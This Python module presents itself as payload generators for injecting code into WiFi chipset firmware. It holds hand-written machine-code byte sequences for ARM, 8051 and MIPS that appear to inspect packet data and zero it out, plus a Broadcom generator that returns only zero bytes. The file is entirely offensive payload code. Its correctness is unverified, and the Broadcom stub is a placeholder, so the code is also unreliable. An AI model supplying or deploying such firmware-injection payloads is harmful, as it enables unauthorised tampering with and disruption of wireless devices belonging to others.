"""
Firmware Payloads — Payload generators for WiFi chipset firmware injection.
"""

import struct


def make_arm_packet_filter(arch: str = 'arm_cortex_r4') -> bytes:
    p = bytearray()
    if arch in ('arm_cortex_r4', 'arm_cortex_m'):
        p += b'\x2D\xE9\xF0\x4F'
        p += b'\x98\xF8\x28\x00'
        p += b'\x08\xB1'
        p += b'\x10\xF8\x04\x1F'
        p += b'\x0E\x29'
        p += b'\x02\xD3'
        p += b'\x00\x70'
        p += b'\xBD\xE8\xF0\x4F'
    else:
        p += b'\x04\xE0\x2D\xE5'
        p += b'\x10\x40\x2D\xE9'
        p += b'\x00\x00\x50\xE3'
        p += b'\x04\x00\x00\x0A'
        p += b'\x04\x00\x51\xE3'
        p += b'\x02\x00\x00\x0A'
        p += b'\x00\x00\xC0\xE5'
        p += b'\x10\x80\xBD\xE8'
    return bytes(p)


def make_broadcom_packet_filter() -> bytes:
    return b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'


def make_8051_packet_filter() -> bytes:
    p = bytearray()
    p += b'\xC0\xE0'
    p += b'\xC0\xD0'
    p += b'\x78\x00'
    p += b'\x79\x00'
    p += b'\xE0'
    p += b'\xB4\x08\x03'
    p += b'\xF0'
    p += b'\xD0\xD0'
    p += b'\xD0\xE0'
    p += b'\x22'
    return bytes(p)


def make_mips_packet_filter() -> bytes:
    p = bytearray()
    p += struct.pack('<I', 0x27BDFFE0)
    p += struct.pack('<I', 0xAFBF001C)
    p += struct.pack('<I', 0xAFA40000)
    p += struct.pack('<I', 0x8C880000)
    p += struct.pack('<I', 0x3108FFFF)
    p += struct.pack('<I', 0x24090800)
    p += struct.pack('<I', 0x15200002)
    p += struct.pack('<I', 0x00000000)
    p += struct.pack('<I', 0xAC800000)
    p += struct.pack('<I', 0x8FBF001C)
    p += struct.pack('<I', 0x27BD0020)
    p += struct.pack('<I', 0x03E00008)
    p += struct.pack('<I', 0x00000000)
    return bytes(p)
